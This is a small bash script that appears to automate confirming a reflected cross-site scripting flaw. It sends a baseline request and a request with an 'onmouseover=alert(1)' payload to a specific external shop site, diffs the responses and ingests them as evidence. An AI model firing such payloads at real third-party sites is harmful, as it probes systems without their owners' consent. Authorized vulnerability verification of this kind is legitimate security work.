#!/bin/bash
# One deterministic call: baseline/exploit diff + evidence ingest + printed ids.
# Usage: accept_one.sh [session_id]  (defaults to /root/current_sid.txt)
set -uo pipefail
SID="${1:-$(cat /root/current_sid.txt 2>/dev/null || true)}"
if [ -z "$SID" ]; then
  echo "ERROR: session id not provided and /root/current_sid.txt is empty" >&2
  exit 1
fi
B='https://wondertech.ua/cables?extra_fields_sl%5Bexport_43%5D%5Bmin%5D=11/2011'
E='https://wondertech.ua/cables?extra_fields_sl%5Bexport_43%5D%5Bmin%5D=11/2011%22%20onmouseover%3D%22alert(1)%22'
OUT="/root/evidence"
mkdir -p "$OUT"

echo "session=$SID"
/root/http_diff.py --baseline "$B" --exploit "$E" --marker onmouseover \
  --json "$OUT/diff_$SID.json" --save-prefix "$OUT/$SID"

echo "=== INGEST ==="
python3 /root/evidence_ingest.py "$SID" "$B" "$E" onmouseover

echo "=== DONE: скопируй массив ids из блока INGEST в evidence_request_ids ==="
